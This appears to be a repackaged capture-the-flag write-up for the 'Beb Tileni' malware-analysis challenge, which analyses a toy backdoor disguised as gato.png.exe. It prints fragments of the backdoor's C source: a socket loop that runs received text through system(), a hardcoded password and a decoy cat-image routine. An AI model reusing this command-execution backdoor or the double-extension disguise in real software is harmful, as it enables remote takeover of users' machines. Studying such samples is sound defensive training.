# Beb Tileni 488 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D67B68A4DD24133`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/Beb Tileni/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Beb%20Tileni/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

Someone sent me this silly cat. He says he can access my bank acount now! Good thing those free bitcoins didnt work. PS: I got back the source code but I still didn't understand it. Flag format: <REDACTED_FLAG> Note: Although this is a malware, it's totally harmless. Your AV may flag it as malicious but it's totally fine to execute it and analyse it.

## Concept

Someone sent me this silly cat. He says he can access my bank acount now! Good thing those free bitcoins didnt work. PS: I got back the source code but I still didn't understand it. Flag format: <REDACTED_FLAG> Note: Although this is a malware, it's totally harmless. Your AV may flag it as malicious but it's totally fine to execute it and analyse it.

## Objective

Reproduce the documented solution for Beb Tileni 488 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TL;DR
- TL;DR (command 2)
- TL;DR (command 3)
- Initial Analysis

## Tools

file

## Phases

### analysis: TL;DR

Malware Type: Backdoor This is a backdoor since it accepts remote commands and extecutes them on the victim's cmd. Socket IP: 127.0.0.1 Password: <REDACTED_SECRET> Exit Command: shutdown Port Number: 15233 Execute the malware .exe file, open ressource monitor *(resmon command)* -> network -> listening ports and look for gato.png.exe process. flag: <REDACTED_FLAG>

```c
while (password) {
    memset(buffer, 0, 256);
    n = recv(newsockfd, buffer, 255, 0);
    if (n == SOCKET_ERROR) {
        printf("ERROR reading from socket\n");
        closesocket(newsockfd);
        break;
    }

    if (strncmp("shutdown", buffer, 8) == 0) {
        send(newsockfd, "Shutting down.\n", 15, 0);
        password = 0;
        closesocket(newsockfd);
        break;
    }

    system(buffer);
    send(newsockfd, "Command executed.\n", 18, 0);
}
```

### analysis: TL;DR (command 2)

Malware Type: Backdoor This is a backdoor since it accepts remote commands and extecutes them on the victim's cmd. Socket IP: 127.0.0.1 Password: <REDACTED_SECRET> Exit Command: shutdown Port Number: 15233 Execute the malware .exe file, open ressource monitor *(resmon command)* -> network -> listening ports and look for gato.png.exe process. flag: <REDACTED_FLAG>

```c
serv_addr.sin_addr.s_addr = inet_addr("127.0.0.1");
```

### analysis: TL;DR (command 3)

Malware Type: Backdoor This is a backdoor since it accepts remote commands and extecutes them on the victim's cmd. Socket IP: 127.0.0.1 Password: <REDACTED_SECRET> Exit Command: shutdown Port Number: 15233 Execute the malware .exe file, open ressource monitor *(resmon command)* -> network -> listening ports and look for gato.png.exe process. flag: <REDACTED_FLAG>

```c
char *correct_password = "who_leaves_their_door_open?";
```

### analysis: Initial Analysis

For this task, we're provided with the malware executable with a double extension .png.exe to hide its purpose and its source code. Running it will display a picture and fire up a terminal with the message Never mind me I'm just updation your windows. Take a look at that cat tho! In malware analysis context, this is a hint that a process is executing in the background and the terminal's message is just a cover for unsespecting users. Scanning the include lines for hints, one library stands out w

```c
#include 
#include 
#include 
#include 
#include 
#include
```

### analysis: Initial Analysis (command 2)

For this task, we're provided with the malware executable with a double extension .png.exe to hide its purpose and its source code. Running it will display a picture and fire up a terminal with the message Never mind me I'm just updation your windows. Take a look at that cat tho! In malware analysis context, this is a hint that a process is executing in the background and the terminal's message is just a cover for unsespecting users. Scanning the include lines for hints, one library stands out w

```c
size_t decoded_length;
    unsigned char* decoded_image = base64_decode(base64_image, strlen(base64_image), &decoded_length);
    if (decoded_image == NULL) {
        printf("Failed to decode image.\n");
        return 1;
    }

    FILE* file = fopen("gato_haker.png", "wb");
    if (!file) {
        printf("Failed to open file for writing.\n");
        free(decoded_image);
        return 1;
    }
    fwrite(decoded_image, 1, decoded_length, file);
    fclose(file);
    free(decoded_image);

    ShellExecute(NULL, "open", "gato_haker.png", NULL, NULL, SW_SHOW);
    // So this why it still displayed a cat picture!!
```

### analysis: Initial Analysis (command 3)

For this task, we're provided with the malware executable with a double extension .png.exe to hide its purpose and its source code. Running it will display a picture and fire up a terminal with the message Never mind me I'm just updation your windows. Take a look at that cat tho! In malware analysis context, this is a hint that a process is executing in the background and the terminal's message is just a cover for unsespecting users. Scanning the include lines for hints, one library stands out w

```c
// Create the socket for backdoor
sockfd = socket(AF_INET, SOCK_STREAM, 0);
if (sockfd == INVALID_SOCKET) {
    printf("ERROR opening socket\n");
    WSACleanup();
    return 1;
}
```

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/Beb Tileni/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Beb%20Tileni/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
